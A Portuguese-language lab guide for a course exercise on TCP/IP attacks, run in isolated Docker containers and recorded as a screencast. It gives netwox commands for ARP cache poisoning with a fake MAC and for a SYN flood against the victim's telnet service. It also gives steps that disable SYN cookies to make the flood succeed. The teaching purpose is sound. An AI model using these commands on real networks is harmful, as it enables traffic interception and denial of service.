# 🧪 Roteiro Prático - Laboratório 06: Vulnerabilidades e Ataques TCP/IP

Este guia contém todos os comandos e passos necessários para executar o laboratório e gravar o **screencast**.

---

## 🏗️ 1. Subindo o Ambiente

No terminal do host (fora do container), execute:
```bash
# Caso precise de sudo:
sudo docker compose up -d --build
```

Abra **3 terminais lado a lado** para a gravação:

* **Terminal 1 (Host / Observador):**
  ```bash
  sudo docker exec -it machine1_host bash
  ```
* **Terminal 2 (Atacante):**
  ```bash
  sudo docker exec -it machine2_atacante bash
  ```
* **Terminal 3 (Vítima):**
  ```bash
  sudo docker exec -it machine3_vitima bash
  ```

---

## 🎯 2. Tarefa 1: ARP Cache Poisoning (Envenenamento de Cache ARP)

### Objetivo:
Mostrar que o protocolo ARP aceita respostas ARP não solicitadas para sobrescrever entradas já existentes na tabela de cache, permitindo personificar um endereço IP (neste exemplo, personificar o Gateway ou o Host).

---

### Passo 1: Verificar e limpar o cache na Vítima
No **Terminal 3 (Vítima)**:
```bash
# Verificar interface e IP
ip addr show eth0

# Verificar cache ARP inicial
arp -n
```
> 💡 *Comentário para o vídeo:* Mostre que o cache ARP está vazio ou não contém a entrada do Host/Gateway.

---

### Passo 2: Executar o ataque sem entrada prévia no cache
No **Terminal 3 (Vítima)**, pegue o endereço MAC da interface `eth0`:
```bash
cat /sys/class/net/eth0/address
```

No **Terminal 2 (Atacante)**:
Execute o comando `netwox 33` direcionado à vítima, informando um MAC falso (ex: `0c:0c:0c:0c:0c:0c`) para o IP do Gateway (`192.168.0.1`):
```bash
netwox 33 -d eth0 -a 0c:0c:0c:0c:0c:0c -b <MAC_DA_VITIMA> -c 2054 -e 2 -f 0c:0c:0c:0c:0c:0c -g "192.168.0.1" -h <MAC_DA_VITIMA> -i 192.168.0.124
```

No **Terminal 3 (Vítima)**:
```bash
arp -n
```
> 💡 *Comentário para o vídeo:* O cache ARP **não** foi alterado, pois a maioria das pilhas TCP/IP ignora pacotes ARP Reply caso não haja uma entrada prévia na tabela para aquele IP.

---

### Passo 3: Criar uma entrada legítima no cache ARP da Vítima
No **Terminal 3 (Vítima)**:
```bash
# Dispara um ping para o Gateway (192.168.0.1) ou para o Host (192.168.0.122)
ping -c 2 192.168.0.1

# Verificar a tabela ARP com a entrada legítima registrada
arp -n
```
> 💡 *Comentário para o vídeo:* Agora a vítima possui o endereço IP do Gateway com o MAC real na tabela ARP.

---

### Passo 4: Executar o ataque novamente com o cache populado
No **Terminal 2 (Atacante)**:
```bash
netwox 33 -d eth0 -a 0c:0c:0c:0c:0c:0c -b <MAC_DA_VITIMA> -c 2054 -e 2 -f 0c:0c:0c:0c:0c:0c -g "192.168.0.1" -h <MAC_DA_VITIMA> -i 192.168.0.124
```

No **Terminal 3 (Vítima)**:
```bash
arp -n
```
> 💡 *Comentário para o vídeo:* Desta vez, a entrada para `192.168.0.1` foi alterada para `0c:0c:0c:0c:0c:0c`! O ataque de ARP Poisoning foi bem sucedido.

---

## 🎯 3. Tarefa 2: Ataque de Inundação SYN (SYN Flooding DoS)

### Objetivo:
Explorar a vulnerabilidade do handshake em 3 vias do TCP enviando sucessivas mensagens `SYN` com IPs forjados, enchendo a fila de conexões pendentes (*backlog*) e impedindo clientes legítimos de conectar.

---

### Passo 1: Preparar o serviço e o kernel na Vítima
No **Terminal 3 (Vítima)**:
```bash
# 1. Iniciar o serviço telnet
service openbsd-inetd start

# 2. Verificar se a porta 23 está aberta (LISTEN)
netstat -na | grep 23

# 3. Desabilitar os SYN Cookies (mecanismo de defesa)
sysctl -w net.ipv4.tcp_syncookies=0

# 4. Reduzir o backlog para facilitar a saturação no teste
sysctl -w net.ipv4.tcp_max_syn_backlog=256
```
> 💡 *Comentário para o vídeo:* Explicar que os `tcp_syncookies` protegem o Linux contra DoS calculando números de sequência criptográficos sem armazenar estado no kernel. Ao desligá-los e reduzir o `tcp_max_syn_backlog`, tornamos o servidor vulnerável à exaustão da fila de conexões.

---

### Passo 2: Testar a conexão legítima inicial
No **Terminal 1 (Host / Observador)**:
```bash
# Conectar no telnet da vítima
telnet 192.168.0.124
# (Pressione Ctrl+] e depois digite 'quit' para sair)
```
> 💡 *Comentário para o vídeo:* A conexão é estabelecida de imediato sem problemas.

---

### Passo 3: Iniciar o ataque SYN Flood no Atacante
No **Terminal 2 (Atacante)**:
```bash
# Dispara flood de pacotes SYN com IPs de origem forjados (spoofed) para a porta 23 da vítima
netwox 76 -i 192.168.0.124 -p 23
```

---

### Passo 4: Observar o efeito na Vítima
No **Terminal 3 (Vítima)**:
```bash
# Observar as conexões presas em SYN_RECV
netstat -nat | grep SYN_RECV

# (Opcional) Capturar pacotes com tcpdump para mostrar a avalanche de requisições SYN
tcpdump -nn -i eth0 port 23 -c 10
```
> 💡 *Comentário para o vídeo:* A fila de conexões do servidor está lotada de conexões incompletas no estado `SYN_RECV`, aguardando o `ACK` final que nunca chegará.

---

### Passo 5: Testar a Negação de Serviço no Host Legítimo
No **Terminal 1 (Host / Observador)**:
```bash
telnet 192.168.0.124
```
> 💡 *Comentário para o vídeo:* A conexão fica travada em `Trying 192.168.0.124...` e não conecta, demonstrando com sucesso a **Negação de Serviço (DoS)**.

---

### Passo 6: Parar o ataque e demonstrar a recuperação
No **Terminal 2 (Atacante)**:
* Pressione `Ctrl + C` para interromper o `netwox 76`.

No **Terminal 1 (Host / Observador)**:
* Tente novamente: `telnet 192.168.0.124` — o serviço volta a responder normalmente.
